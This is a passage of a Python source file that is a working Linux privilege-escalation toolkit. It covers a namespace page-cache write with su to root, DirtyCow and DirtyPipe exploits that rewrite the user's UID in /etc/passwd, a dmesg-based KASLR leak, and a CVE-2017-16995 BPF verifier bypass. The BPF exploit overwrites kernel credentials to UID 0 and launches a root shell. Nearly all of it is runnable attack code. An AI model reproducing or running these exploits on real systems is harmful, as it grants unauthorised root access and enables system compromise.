                env=env, stdout=None, stderr=subprocess.STDOUT)
            proc.wait(timeout=120)
            result_code = proc.returncode
        except FileNotFoundError:
            print('[-] unshare command not found')
            return 1
        except subprocess.TimeoutExpired:
            proc.kill()
            proc.wait()
            print('[-] unshare subprocess timed out (120s)')
            return 1

        if result_code == 0:
            # Page cache write succeeded — su from HOST namespace
            import pwd
            try:
                username = pwd.getpwuid(os.getuid()).pw_name
            except Exception:
                username = 'root'
            print('[+++] Page cache write done — spawning root shell from host...')
            _spawn_shell_as(username)
            return 0
        print('[-] LPE failed in namespace (exit {})'.format(result_code))
        return 1

def _spawn_shell():
    """Spawn an interactive root shell."""
    os.environ['PATH'] = '/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin'
    os.environ.setdefault('HOME', '/root')
    os.environ.setdefault('TERM', 'xterm')
    os.environ.setdefault('PS1', 'root# ')
    try:
        os.execvp('/bin/sh', ['/bin/sh'])
    except Exception:
        try:
            os.execvp('/bin/bash', ['/bin/bash'])
        except Exception:
            os._exit(1)

def _spawn_shell_as(username):
    """Spawn a root shell via su after UID flip.

    Checks actual UID in /etc/passwd first, then execs su directly
    (inherits the terminal, so su doesn't complain about TTY).
    """
    os.environ['PATH'] = '/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin'
    os.environ.setdefault('TERM', 'xterm')

    # Check actual UID in /etc/passwd via getpwnam (reads page cache)
    import pwd
    try:
        pw = pwd.getpwnam(username)
        if pw.pw_uid != 0:
            print('[-] UID is still {} in /etc/passwd — page cache write failed'.format(pw.pw_uid))
            print('    The page cache was not modified by the exploit.')
            print('    This kernel may be patched or the write did not trigger the vuln.')
            os._exit(1)
    except KeyError:
        print('[-] User {} not found in /etc/passwd'.format(username))
        os._exit(1)

    print('[+++] UID is 0 in /etc/passwd for {} — exec su...'.format(username))
    # Directly exec su — inherits the terminal (no subprocess)
    try:
        os.execvp('su', ['su', username])
    except Exception as e:
        print('[-] su exec failed: {}'.format(e))

    # Fallback: try login -f
    try:
        os.execvp('login', ['login', '-f', username])
    except Exception:
        pass

    print('')
    print('[!] Automatic shell spawn failed but UID IS 0 in page cache.')
    print('    Run manually: su {} (may need password)'.format(username))
    print('    The page cache write is ephemeral — act before drop_caches.')
    os._exit(1)

# ═══════════════════════════════════════════════════════════════════════════════
# VARIANT 5: DirtyCow (CVE-2016-5195) — COW race page-cache write
# ═══════════════════════════════════════════════════════════════════════════════

MADV_DONTNEED = 4
MAP_PRIVATE = 0x0002
PROT_READ_MM = 0x0001

_dc_libc = ctypes.CDLL(ctypes.util.find_library("c") or "libc.so.6", use_errno=True)
_dc_libc.mmap.restype = ctypes.c_void_p
_dc_libc.mmap.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_int,
                          ctypes.c_int, ctypes.c_int, ctypes.c_long]
_dc_libc.madvise.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_int]
_dc_libc.munmap.argtypes = [ctypes.c_void_p, ctypes.c_size_t]

def dirty_cow_available():
    """DirtyCow (CVE-2016-5195): affects kernel 2.6.22 - 4.8.3.
    Fixed upstream in 4.8.3; distros backported to 4.4.x etc.
    Try if kernel < 4.9 (might be unpatched on custom builds)."""
    try:
        kv = subprocess.check_output(['uname', '-r'], stderr=subprocess.PIPE).decode().strip()
        parts = kv.split('-')[0].split('.')
        major, minor = int(parts[0]), int(parts[1])
        if major < 4 or (major == 4 and minor < 9):
            return True
        return False
    except:
        return True  # If we can't determine, try anyway

def dirty_cow_lpe_passwd(target_uid=None, target_file='/etc/passwd'):
    """DirtyCow LPE: race madvise(MADV_DONTNEED) + write(/proc/self/mem)
    to modify /etc/passwd page cache. Changes UID to 0."""
    import threading as _threading
    if target_uid is None:
        orig = os.environ.get('_CF_ORIG_UID')
        target_uid = int(orig) if orig else os.getuid()
    with open(target_file, "rb") as f:
        passwd_data = f.read()
    uid_str = str(target_uid).encode()
    search = b':' + uid_str + b':'
    idx = passwd_data.find(search)
    if idx < 0:
        print('[-] DirtyCow: UID {} not found in {}'.format(target_uid, target_file))
        return False
    uid_offset = idx + 1
    line_start = passwd_data.rfind(b'\n', 0, uid_offset) + 1
    username = passwd_data[line_start:passwd_data.find(b':', line_start)].decode()
    patch = b'0' * len(uid_str)
    print('[*] DirtyCow target: {} UID={} offset={} patch={}'.format(
        username, target_uid, uid_offset, patch.decode()))

    fd = os.open(target_file, os.O_RDONLY)
    fsize = os.fstat(fd).st_size
    map_addr = _dc_libc.mmap(0, fsize, PROT_READ_MM, MAP_PRIVATE, fd, 0)
    if not map_addr or map_addr == ctypes.c_void_p(-1).value:
        print('[-] DirtyCow: mmap failed')
        os.close(fd)
        return False
    try:
        mem_fd = os.open('/proc/self/mem', os.O_RDWR)
        try:
            stop = _threading.Event()
            def _madvise():
                while not stop.is_set():
                    _dc_libc.madvise(ctypes.c_void_p(map_addr + uid_offset),
                                     ctypes.c_size_t(len(uid_str)), MADV_DONTNEED)
            def _write():
                while not stop.is_set():
                    try:
                        os.lseek(mem_fd, map_addr + uid_offset, os.SEEK_SET)
                        os.write(mem_fd, patch)
                    except OSError:
                        pass
            t1 = _threading.Thread(target=_madvise)
            t2 = _threading.Thread(target=_write)
            t1.start(); t2.start()
            for i in range(20):
                time.sleep(0.5)
                with open(target_file, "rb") as f:
                    result = f.read()
                new_uid = result[uid_offset:uid_offset + len(uid_str)]
                if new_uid == patch:
                    print('[+] DirtyCow: UID changed to {} ({}s)'.format(
                        new_uid.decode(), (i + 1) * 0.5))
                    stop.set()
                    t1.join(timeout=1); t2.join(timeout=1)
                    return True
            stop.set()
            t1.join(timeout=1); t2.join(timeout=1)
            print('[-] DirtyCow: failed after 10s (likely patched)')
            return False
        finally:
            os.close(mem_fd)
    finally:
        _dc_libc.munmap(ctypes.c_void_p(map_addr), ctypes.c_size_t(fsize))
        os.close(fd)

# ═══════════════════════════════════════════════════════════════════════════════
# VARIANT 6: DirtyPipe (CVE-2022-0847) — pipe buffer CAN_MERGE page-cache write
# ═══════════════════════════════════════════════════════════════════════════════

def dirty_pipe_available():
    """DirtyPipe (CVE-2022-0847): affects kernel 5.8 - 5.16.11."""
    try:
        kv = subprocess.check_output(['uname', '-r'], stderr=subprocess.PIPE).decode().strip()
        parts = kv.split('-')[0].split('.')
        major, minor = int(parts[0]), int(parts[1])
        if major == 5 and 8 <= minor <= 16:
            return True
        return False
    except:
        return False

def dirty_pipe_lpe_passwd(target_uid=None, target_file='/etc/passwd'):
    """DirtyPipe LPE: fill pipe, drain, splice 1 byte from file, write patch.
    The CAN_MERGE flag makes the write go to the file's page cache page."""
    if target_uid is None:
        orig = os.environ.get('_CF_ORIG_UID')
        target_uid = int(orig) if orig else os.getuid()
    with open(target_file, "rb") as f:
        passwd_data = f.read()
    uid_str = str(target_uid).encode()
    search = b':' + uid_str + b':'
    idx = passwd_data.find(search)
    if idx < 0:
        print('[-] DirtyPipe: UID {} not found'.format(target_uid))
        return False
    uid_offset = idx + 1
    line_start = passwd_data.rfind(b'\n', 0, uid_offset) + 1
    username = passwd_data[line_start:passwd_data.find(b':', line_start)].decode()
    patch = b'0' * len(uid_str)
    print('[*] DirtyPipe target: {} UID={} offset={}'.format(
        username, target_uid, uid_offset))

    pipe_r, pipe_w = os.pipe()
    file_fd = os.open(target_file, os.O_RDONLY)
    try:
        # Step 1: Fill the pipe to set PIPE_BUF_FLAG_CAN_MERGE on all buffers
        F_GETPIPE_SZ = getattr(os, 'F_GETPIPE_SZ', 1032)
        pipe_sz = os.fcntl(pipe_w, F_GETPIPE_SZ)
        os.write(pipe_w, b'\x00' * pipe_sz)
        # Step 2: Drain the pipe — buffers freed but CAN_MERGE flag persists
        total_read = 0
        while total_read < pipe_sz:
            total_read += len(os.read(pipe_r, pipe_sz - total_read))
        # Step 3: Splice 1 byte from file at (uid_offset - 1) into pipe
        # This loads the file's page into a pipe buffer with CAN_MERGE
        n = do_splice(file_fd, pipe_w, 1, offset_src=uid_offset - 1)
        if n < 1:
            print('[-] DirtyPipe: splice failed ({})'.format(n))
            return False
        # Step 4: Write patch to pipe — merges with file's page cache page
        os.write(pipe_w, patch)
        # Check result
        with open(target_file, "rb") as f:
            result = f.read()
        new_uid = result[uid_offset:uid_offset + len(uid_str)]
        if new_uid == patch:
            print('[+] DirtyPipe: UID changed to {}!'.format(new_uid.decode()))
            return True
        print('[-] DirtyPipe: page cache not modified (kernel patched?)')
        return False
    finally:
        os.close(file_fd)
        os.close(pipe_r)
        os.close(pipe_w)


# ═══════════════════════════════════════════════════════════════════════════════
# VARIANT 7: dmesg KASLR Bypass — kernel address leak
# ═══════════════════════════════════════════════════════════════════════════════

def dmesg_kaslr_bypass():
    """Read dmesg, extract kernel addresses, calculate KASLR offset.

    On kernels without dmesg_restrict, dmesg leaks kernel pointers.
    This defeats KASLR and gives us actual kernel symbol addresses.
    """
    import re as _re
    # Check dmesg_restrict
    restrict = _read_one_line('/proc/sys/kernel/dmesg_restrict')
    if restrict == '1':
        print('[-] dmesg_restrict=1 — cannot read dmesg')
        return None

    # Read dmesg
    try:
        result = subprocess.run(['dmesg'], stdout=subprocess.PIPE,
                                stderr=subprocess.PIPE,
                                universal_newlines=True, timeout=5)
        dmesg_text = result.stdout
    except Exception as e:
        print('[-] dmesg read failed: {}'.format(e))
        return None

    if not dmesg_text:
        print('[-] dmesg output empty')
        return None

    # Extract kernel addresses (ffffffffXXXXXXXX on x86_64)
    addr_pattern = _re.compile(r'(ffffffff[0-9a-f]{8})\b', _re.IGNORECASE)
    addresses = set()
    for line in dmesg_text.split('\n'):
        for m in addr_pattern.findall(line):
            addresses.add(m.lower())

    if not addresses:
        print('[-] No kernel addresses found in dmesg')
        return None

    addrs = sorted(addresses)
    print('[+] Found {} kernel addresses in dmesg:'.format(len(addrs)))
    for a in addrs[:10]:
        print('    {}'.format(a))
    if len(addrs) > 10:
        print('    ... and {} more'.format(len(addrs) - 10))

    # The kernel text starts at ffffffff81000000 on x86_64
    # With KASLR, it's shifted by a random offset
    # The lowest address tells us approximately where the kernel starts
    info = {'addresses': addrs, 'dmesg_text': dmesg_text}

    # Try to find the kernel text base
    # On x86_64, kernel text is at ffffffff81000000 + KASLR_offset
    # The KASLR offset is a multiple of 0x200000 (2MB)
    min_addr = min(int(a, 16) for a in addrs)
    max_addr = max(int(a, 16) for a in addrs)
    info['min_addr'] = min_addr
    info['max_addr'] = max_addr

    # The default kernel base is ffffffff81000000
    # KASLR shifts it by a multiple of 2MB
    default_base = 0xffffffff81000000
    # The lowest kernel text address is typically around ffffffff81000000
    # With KASLR, the offset = min_addr - default_base, rounded down to 2MB
    kaslr_offset = (min_addr - default_base) & ~0x1fffff
    info['kaslr_offset'] = kaslr_offset
    info['kernel_base'] = default_base + kaslr_offset
    print('[*] Estimated kernel base: {:#x}'.format(info['kernel_base']))
    print('[*] KASLR offset: {:#x}'.format(kaslr_offset))

    # Also try to find specific symbols in dmesg
    # Common patterns: "address ffffffffXXXX" or function names
    for line in dmesg_text.split('\n'):
        lower = line.lower()
        if 'modprobe' in lower or 'commit_creds' in lower:
            print('  [!] Interesting dmesg line: {}'.format(line.strip()[:200]))

    return info


# ═══════════════════════════════════════════════════════════════════════════════
# VARIANT 8: BPF Verifier Bypass — kernel read/write → LPE
# ═══════════════════════════════════════════════════════════════════════════════

# BPF syscall number on x86_64
_BPF_SYSCALL = 321

# BPF command types
BPF_MAP_CREATE = 0
BPF_MAP_LOOKUP_ELEM = 1
BPF_MAP_UPDATE_ELEM = 2
BPF_PROG_LOAD = 5

# BPF map types
BPF_MAP_TYPE_ARRAY = 2

# BPF program types
BPF_PROG_TYPE_SOCKET_FILTER = 1

# BPF instruction opcodes
BPF_CLASS_LD = 0x00
BPF_CLASS_LDX = 0x01
BPF_CLASS_ST = 0x02
BPF_CLASS_STX = 0x03
BPF_CLASS_ALU = 0x04
BPF_CLASS_JMP = 0x05
BPF_CLASS_ALU64 = 0x07
BPF_SIZE_W = 0x00
BPF_SIZE_H = 0x08
BPF_SIZE_B = 0x10
BPF_SIZE_DW = 0x18
BPF_MODE_IMM = 0x00
BPF_MODE_MEM = 0x60
BPF_OP_ADD = 0x00
BPF_OP_MUL = 0x20
BPF_OP_AND = 0x50
BPF_OP_OR = 0x40
BPF_OP_LSH = 0x60
BPF_OP_RSH = 0x70
BPF_OP_NEG = 0x80
BPF_OP_MOV = 0xb0
BPF_OP_ARSH = 0xc0
BPF_JMP_JA = 0x00
BPF_JMP_JEQ = 0x10
BPF_JMP_JGT = 0x20
BPF_JMP_JGE = 0x30
BPF_JMP_JNE = 0x50
BPF_JMP_CALL = 0x80
BPF_JMP_EXIT = 0x90
BPF_SRC_K = 0x00
BPF_SRC_X = 0x08
BPF_PSEUDO_MAP_FD = 0x01

_bpf_libc = ctypes.CDLL(ctypes.util.find_library("c") or "libc.so.6", use_errno=True)
_bpf_libc.syscall.restype = ctypes.c_long

def _bpf_insn(opcode, dst, src, off, imm):
    """Build a single BPF instruction (8 bytes).

    Format: opcode(1) + regs(1) + off(2) + imm(4) = 8 bytes.
    off is signed 16-bit, imm is signed 32-bit — masked to unsigned for pack.
    """
    off_u16 = off & 0xffff
    imm_u32 = imm & 0xffffffff
    return struct.pack('BBHI', opcode, (dst | (src << 4)), off_u16, imm_u32)

def _bpf_ld_map_fd(reg, map_fd):
    """Load map fd into register (BPF_LD_IMM64 — 2 instructions, 16 bytes)."""
    # First insn: code=0x18 (LD|DW|IMM), dst=reg, src=PSEUDO_MAP_FD(1), imm=map_fd
    # Second insn: code=0x00, imm=0 (upper 32 bits)
    return (_bpf_insn(0x18, reg, BPF_PSEUDO_MAP_FD, 0, map_fd) +
            _bpf_insn(0x00, 0, 0, 0, 0))

def _bpf_call(helper_id):
    """BPF helper function call."""
    return _bpf_insn(BPF_CLASS_JMP | BPF_JMP_CALL, 0, 0, 0, helper_id)

def _bpf_exit():
    """BPF program exit."""
    return _bpf_insn(BPF_CLASS_JMP | BPF_JMP_EXIT, 0, 0, 0, 0)

def _bpf_mov64_imm(dst, imm):
    """R(dst) = imm (64-bit)."""
    return _bpf_insn(BPF_CLASS_ALU64 | BPF_OP_MOV | BPF_SRC_K, dst, 0, 0, imm)

def _bpf_mov64_reg(dst, src):
    """R(dst) = R(src) (64-bit)."""
    return _bpf_insn(BPF_CLASS_ALU64 | BPF_OP_MOV | BPF_SRC_X, dst, src, 0, 0)

def _bpf_add64_imm(dst, imm):
    """R(dst) += imm (64-bit)."""
    return _bpf_insn(BPF_CLASS_ALU64 | BPF_OP_ADD | BPF_SRC_K, dst, 0, 0, imm)

def _bpf_add64_reg(dst, src):
    """R(dst) += R(src) (64-bit)."""
    return _bpf_insn(BPF_CLASS_ALU64 | BPF_OP_ADD | BPF_SRC_X, dst, src, 0, 0)

def _bpf_stx_w(dst_reg, src_reg, off):
    """*(u32*)(R(dst) + off) = R(src)."""
    return _bpf_insn(BPF_CLASS_STX | BPF_SIZE_W | BPF_MODE_MEM, dst_reg, src_reg, off, 0)

def _bpf_ldx_dw(dst_reg, src_reg, off):
    """R(dst) = *(u64*)(R(src) + off)."""
    return _bpf_insn(BPF_CLASS_LDX | BPF_SIZE_DW | BPF_MODE_MEM, dst_reg, src_reg, off, 0)

def _bpf_jeq_reg(dst, src, off):
    """if R(dst) == R(src) goto +off."""
    return _bpf_insn(BPF_CLASS_JMP | BPF_JMP_JEQ | BPF_SRC_X, dst, src, off, 0)

def _bpf_jne_imm(dst, imm, off):
    """if R(dst) != imm goto +off."""
    return _bpf_insn(BPF_CLASS_JMP | BPF_JMP_JNE | BPF_SRC_K, dst, 0, off, imm)

def _bpf_jeq_imm(dst, imm, off):
    """if R(dst) == imm goto +off."""
    return _bpf_insn(BPF_CLASS_JMP | BPF_JMP_JEQ | BPF_SRC_K, dst, 0, off, imm)

def _bpf_ja(off):
    """goto +off."""
    return _bpf_insn(BPF_CLASS_JMP | BPF_JMP_JA, 0, 0, off, 0)

def _bpf_create_map(map_type, key_size, value_size, max_entries):
    """Create a BPF map. Returns fd or -1."""
    # struct bpf_attr { u32 map_type; u32 key_size; u32 value_size; u32 max_entries; }
    # On 4.4, the struct is only 16 bytes (4 u32 fields)
    attr = struct.pack('IIII', map_type, key_size, value_size, max_entries)
    attr_buf = ctypes.create_string_buffer(attr)
    ret = _bpf_libc.syscall(_BPF_SYSCALL, BPF_MAP_CREATE,
                            ctypes.cast(attr_buf, ctypes.c_void_p), ctypes.c_uint(len(attr)))
    if ret < 0:
        err = ctypes.get_errno()
        return -1, err
    return int(ret), 0

def _bpf_map_update(map_fd, key, value):
    """Update a BPF map element."""
    # struct bpf_attr { u32 map_fd; u32 pad; u64 key; u64 value; u64 flags; }
    key_buf = ctypes.create_string_buffer(key)
    val_buf = ctypes.create_string_buffer(value)
    attr = struct.pack('IIQQQ', map_fd, 0,
                       ctypes.addressof(key_buf),
                       ctypes.addressof(val_buf), 0)
    attr_buf = ctypes.create_string_buffer(attr)
    ret = _bpf_libc.syscall(_BPF_SYSCALL, BPF_MAP_UPDATE_ELEM,
                            ctypes.cast(attr_buf, ctypes.c_void_p), ctypes.c_uint(len(attr)))
    if ret < 0:
        err = ctypes.get_errno()
        return False, err
    return True, 0

def _bpf_map_lookup(map_fd, key, value_size):
    """Lookup a BPF map element. Returns value bytes or None."""
    key_buf = ctypes.create_string_buffer(key)
    val_buf = ctypes.create_string_buffer(value_size)
    attr = struct.pack('IIQQQ', map_fd, 0,
                       ctypes.addressof(key_buf),
                       ctypes.addressof(val_buf), 0)
    attr_buf = ctypes.create_string_buffer(attr)
    ret = _bpf_libc.syscall(_BPF_SYSCALL, BPF_MAP_LOOKUP_ELEM,
                            ctypes.cast(attr_buf, ctypes.c_void_p), ctypes.c_uint(len(attr)))
    if ret < 0:
        return None
    return val_buf.raw[:value_size]

def _bpf_load_prog(insns, prog_type=BPF_PROG_TYPE_SOCKET_FILTER, license_str=b'GPL'):
    """Load a BPF program. Returns fd or (-1, errno)."""
    # struct bpf_attr { u32 prog_type; u32 insn_cnt; u64 insns; u64 license; u32 log_level; u32 log_size; u64 log_buf; }
    # On 4.4, the struct layout:
    # u32 prog_type, u32 insn_cnt, u64 insns, u64 license, u32 log_level, u32 log_size, u64 log_buf
    insns_buf = ctypes.create_string_buffer(insns)
    lic_buf = ctypes.create_string_buffer(license_str)
    log_size = 65536
    log_buf = ctypes.create_string_buffer(log_size)
    # struct bpf_attr for BPF_PROG_LOAD on 4.4:
    # u32 prog_type, u32 insn_cnt, u64 insns, u64 license,
    # u32 log_level, u32 log_size, u64 log_buf
    # Total: 4+4+8+8+4+4+8 = 40 bytes
    attr = struct.pack('IIQQIIQ',
                       prog_type, len(insns) // 8,
                       ctypes.addressof(insns_buf),
                       ctypes.addressof(lic_buf),
                       1,  # log_level
                       log_size,
                       ctypes.addressof(log_buf))
    attr_buf = ctypes.create_string_buffer(attr)
    ret = _bpf_libc.syscall(_BPF_SYSCALL, BPF_PROG_LOAD,
                            ctypes.cast(attr_buf, ctypes.c_void_p), ctypes.c_uint(len(attr)))
    if ret < 0:
        err = ctypes.get_errno()
        return -1, err, log_buf.raw[:log_size].rstrip(b'\x00')
    return int(ret), 0, log_buf.raw[:log_size].rstrip(b'\x00')

def bpf_available():
    """Check if unprivileged BPF is available."""
    disabled = _read_one_line('/proc/sys/kernel/unprivileged_bpf_disabled')
    if disabled in ('1', '2'):
        return False
    # Try creating a map
    fd, err = _bpf_create_map(BPF_MAP_TYPE_ARRAY, 4, 4, 1)
    if fd < 0:
        return False
    os.close(fd)
    return True

def bpf_lpe():
    """CVE-2017-16995: BPF verifier bypass → kernel R/W → cred overwrite → root.

    The verifier sign-extends BPF_MOV32_IMM but runtime zero-extends.
    BPF_MOV32_IMM(r2, 0xFFFFFFFF): verifier thinks r2 = -1 (sign-extended),
    runtime: r2 = 0x00000000FFFFFFFF. JNE(r2, 0xFFFFFFFF) is FALSE for
    verifier (r2 == -1 == -1) but TRUE at runtime (0x00000000FFFFFFFF !=
    0xFFFFFFFFFFFFFFFF), hiding exploit code from the verifier.

    Fixed in 4.4.101 (upstream), 4.4.0-116 (Ubuntu). Vulnerable on <= 4.4.0-87.
    """
    print('[*] BPF LPE: CVE-2017-16995 verifier bypass → cred overwrite')

    # Step 1: Create BPF map (3 entries: op, address, value)
    map_fd, err = _bpf_create_map(BPF_MAP_TYPE_ARRAY, 4, 8, 3)
    if map_fd < 0:
        print('[-] BPF map creation failed (errno {})'.format(err))
        return False
    print('[+] BPF map created (fd={})'.format(map_fd))

    # Step 2: Load BPF program with verifier bypass
    prog_fd, err, log = _bpf_try_cve201716995(map_fd)
    if prog_fd < 0:
        print('[-] BPF program load failed (errno {})'.format(err))
        if log:
            log_str = log.decode('utf-8', errors='replace')
            for line in log_str.split('\n')[-5:]:
                if line.strip():
                    print('    verifier: {}'.format(line[:120]))
        os.close(map_fd)
        return False
    print('[+] BPF program loaded (fd={}) — verifier bypassed!'.format(prog_fd))

    # Step 3: Create socketpair and attach BPF program
    try:
        sock_a, sock_b = socket.socketpair(socket.AF_UNIX, socket.SOCK_DGRAM, 0)
    except Exception as e:
        print('[-] socketpair failed: {}'.format(e))
        os.close(prog_fd)
        os.close(map_fd)
        return False

    SO_ATTACH_BPF = 50
    try:
        sock_b.setsockopt(socket.SOL_SOCKET, SO_ATTACH_BPF, struct.pack('I', prog_fd))
    except Exception as e:
        print('[-] SO_ATTACH_BPF failed: {}'.format(e))
        sock_a.close()
        sock_b.close()
        os.close(prog_fd)
        os.close(map_fd)
        return False
    print('[+] BPF program attached to socket')

    # Step 4: Exploit — find cred and overwrite for root
    result = _bpf_exploit_cred(map_fd, sock_a, sock_b)

    sock_a.close()
    sock_b.close()
    os.close(prog_fd)
    os.close(map_fd)
    return result

def _bpf_try_cve201716995(map_fd):
    """Build BPF program exploiting CVE-2017-16995 (sign/zero extension confusion).

    The verifier tracks BPF_MOV32_IMM as sign-extended, but the runtime
    zero-extends. This lets us hide arbitrary kernel R/W code from the verifier.

    Operations (selected via map[0]):
      0 = return frame pointer to map[2]
      1 = return sk_buff pointer to map[2]
      2 = read *(u64*)map[1], result to map[2]
      3 = write map[2] to *(u64*)map[1]
    """
    insns = b''

    # === BPF_DISABLE_VERIFIER (4 insns) ===
    # r2 = (u32)0xFFFFFFFF — verifier: r2 = -1 (sign-extended), runtime: 0x00000000FFFFFFFF
    insns += _bpf_insn(BPF_CLASS_ALU | BPF_OP_MOV | BPF_SRC_K, 2, 0, 0, 0xffffffff)
    # if (r2 != 0xFFFFFFFF) goto +2 — verifier: FALSE (no jump), runtime: TRUE (jump past exit)
    insns += _bpf_insn(BPF_CLASS_JMP | BPF_JMP_JNE | BPF_SRC_K, 2, 0, 2, 0xffffffff)
    # exit(0) — dead code at runtime, only verifier-reachable
    insns += _bpf_mov64_imm(0, 0)
    insns += _bpf_exit()

    # === Exploit code (hidden from verifier) ===

    # Save skb context to stack
    insns += _bpf_insn(BPF_CLASS_STX | BPF_SIZE_DW | BPF_MODE_MEM, 10, 1, -16, 0)

    # r9 = map_fd
    insns += _bpf_ld_map_fd(9, map_fd)

    # --- BPF_MAP_GET(0, r6): r6 = map[0] = op ---
    insns += _bpf_mov64_reg(1, 9)
    insns += _bpf_mov64_reg(2, 10)
    insns += _bpf_add64_imm(2, -4)
    insns += _bpf_insn(BPF_CLASS_ST | BPF_SIZE_W | BPF_MODE_MEM, 10, 0, -4, 0)
    insns += _bpf_call(1)
    insns += _bpf_jne_imm(0, 0, 1)
    insns += _bpf_exit()
    insns += _bpf_ldx_dw(6, 0, 0)

    # --- BPF_MAP_GET(1, r7): r7 = map[1] = address ---
    insns += _bpf_mov64_reg(1, 9)
    insns += _bpf_mov64_reg(2, 10)
    insns += _bpf_add64_imm(2, -4)
    insns += _bpf_insn(BPF_CLASS_ST | BPF_SIZE_W | BPF_MODE_MEM, 10, 0, -4, 1)
    insns += _bpf_call(1)
    insns += _bpf_jne_imm(0, 0, 1)
    insns += _bpf_exit()
    insns += _bpf_ldx_dw(7, 0, 0)

    # --- BPF_MAP_GET(2, r8): r8 = map[2] = value ---
    insns += _bpf_mov64_reg(1, 9)
    insns += _bpf_mov64_reg(2, 10)
    insns += _bpf_add64_imm(2, -4)
    insns += _bpf_insn(BPF_CLASS_ST | BPF_SIZE_W | BPF_MODE_MEM, 10, 0, -4, 2)
    insns += _bpf_call(1)
    insns += _bpf_jne_imm(0, 0, 1)
    insns += _bpf_exit()
    insns += _bpf_ldx_dw(8, 0, 0)

    # r2 = r0 (map value slot for writing result)
    insns += _bpf_mov64_reg(2, 0)
    insns += _bpf_mov64_imm(0, 0)

    # op == 0: return frame pointer
    insns += _bpf_jne_imm(6, 0, 2)
    insns += _bpf_insn(BPF_CLASS_STX | BPF_SIZE_DW | BPF_MODE_MEM, 2, 10, 0, 0)
    insns += _bpf_exit()

    # op == 1: return sk_buff pointer
    insns += _bpf_jne_imm(6, 1, 3)
    insns += _bpf_ldx_dw(3, 10, -16)
    insns += _bpf_insn(BPF_CLASS_STX | BPF_SIZE_DW | BPF_MODE_MEM, 2, 3, 0, 0)
    insns += _bpf_exit()

    # op == 2: read *(u64*)r7 → map[2]
    insns += _bpf_jne_imm(6, 2, 3)
    insns += _bpf_ldx_dw(3, 7, 0)
    insns += _bpf_insn(BPF_CLASS_STX | BPF_SIZE_DW | BPF_MODE_MEM, 2, 3, 0, 0)
    insns += _bpf_exit()

    # op == 3: write r8 → *(u64*)r7
    insns += _bpf_insn(BPF_CLASS_STX | BPF_SIZE_DW | BPF_MODE_MEM, 7, 8, 0, 0)
    insns += _bpf_exit()

    return _bpf_load_prog(insns)


def _bpf_send_cmd(map_fd, sock_a, op, addr, value):
    """Send command via BPF program and return result from map[2]."""
    _bpf_map_update(map_fd, struct.pack('I', 0), struct.pack('Q', op))
    _bpf_map_update(map_fd, struct.pack('I', 1), struct.pack('Q', addr))
    _bpf_map_update(map_fd, struct.pack('I', 2), struct.pack('Q', value))
    sock_a.send(b'\x00' * 64)
    result = _bpf_map_lookup(map_fd, struct.pack('I', 2), 8)
    if result is None:
        return 0
    return struct.unpack('Q', result)[0]


def _bpf_exploit_cred(map_fd, sock_a, sock_b):
    """Use BPF kernel R/W to find cred structure and overwrite for root."""
    uid = os.getuid()
    print('[*] Current UID: {}'.format(uid))

    # Get sk_buff address
    skbuff = _bpf_send_cmd(map_fd, sock_a, 1, 0, 0)
    if skbuff < 0xffff000000000000:
        print('[-] Failed to get sk_buff (0x{:016x})'.format(skbuff))
        return False
    print('[+] sk_buff at 0x{:016x}'.format(skbuff))

    # Read sk_buff->sk (offset 24 on 4.4 x86_64)
    sock_addr = _bpf_send_cmd(map_fd, sock_a, 2, skbuff + 24, 0)
    if sock_addr < 0xffff000000000000:
        print('[-] Failed to read sk_buff->sk (0x{:016x})'.format(sock_addr))
        return False
    print('[+] sock struct at 0x{:016x}'.format(sock_addr))

    # Scan sock for sk_rcvtimeo (0x7FFFFFFFFFFFFFFF) to find sk_peer_cred
    cred_addr = 0
    scan_addr = sock_addr
    for i in range(100):
        val = _bpf_send_cmd(map_fd, sock_a, 2, scan_addr, 0)
        if val == 0x7fffffffffffffff:
            # sk_peer_cred is at scan_addr - 8
            cred_addr = _bpf_send_cmd(map_fd, sock_a, 2, scan_addr - 8, 0)
            if cred_addr < 0xffff000000000000:
                scan_addr += 8
                continue
            # Verify UID: cred+0 = usage(4) + uid(4), uid = upper 32 bits
            test_val = _bpf_send_cmd(map_fd, sock_a, 2, cred_addr, 0)
            test_uid = (test_val >> 32) & 0xFFFFFFFF
            if test_uid != uid:
                scan_addr += 8
                continue
            print('[+] sk_rcvtimeo at offset +{} (0x{:016x})'.format(i * 8, scan_addr))
            print('[+] cred at 0x{:016x}, uid={}'.format(cred_addr, test_uid))
            break
        scan_addr += 8
    else:
        print('[-] Failed to find sk_rcvtimeo / cred in sock structure')
        return False

    # Overwrite cred: preserve usage, set uid/gid=0, caps=all
    print('[*] Hammering cred at 0x{:016x}'.format(cred_addr))
    orig = _bpf_send_cmd(map_fd, sock_a, 2, cred_addr, 0) & 0xFFFFFFFF
    _bpf_send_cmd(map_fd, sock_a, 3, cred_addr + 0, orig)      # usage + uid=0
    _bpf_send_cmd(map_fd, sock_a, 3, cred_addr + 8, 0)        # gid=0 + suid=0
    _bpf_send_cmd(map_fd, sock_a, 3, cred_addr + 16, 0)       # sgid=0 + euid=0
    _bpf_send_cmd(map_fd, sock_a, 3, cred_addr + 24, 0)       # egid=0 + fsuid=0
    _bpf_send_cmd(map_fd, sock_a, 3, cred_addr + 32, 0)       # fsgid=0 + securebits=0
    _bpf_send_cmd(map_fd, sock_a, 3, cred_addr + 40, 0xFFFFFFFFFFFFFFFF)  # cap_inheritable
    _bpf_send_cmd(map_fd, sock_a, 3, cred_addr + 48, 0xFFFFFFFFFFFFFFFF)  # cap_permitted
    _bpf_send_cmd(map_fd, sock_a, 3, cred_addr + 56, 0xFFFFFFFFFFFFFFFF)  # cap_effective
    print('[+] Credentials patched!')

    # Verify
    new_uid = os.getuid()
    print('[*] New UID: {}'.format(new_uid))
    if new_uid != 0:
        print('[-] UID not 0 — cred overwrite may have failed')
        return False

    print('[+] Got root! Launching shell...')
    os.environ['HOME'] = '/root'
    os.environ['PATH'] = '/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin'
    os.environ['PS1'] = '\\u@\\h:\\w\\$ '
    # Try bash first (expands \u@\h:\w), fall back to sh with simple prompt
    for shell in ['/bin/bash', '/bin/sh']:
        if os.path.isfile(shell):
            try:
                os.execvp(shell, [shell, '-i'])
            except Exception as e:
                print('[-] exec {} failed: {}'.format(shell, e))
    return True


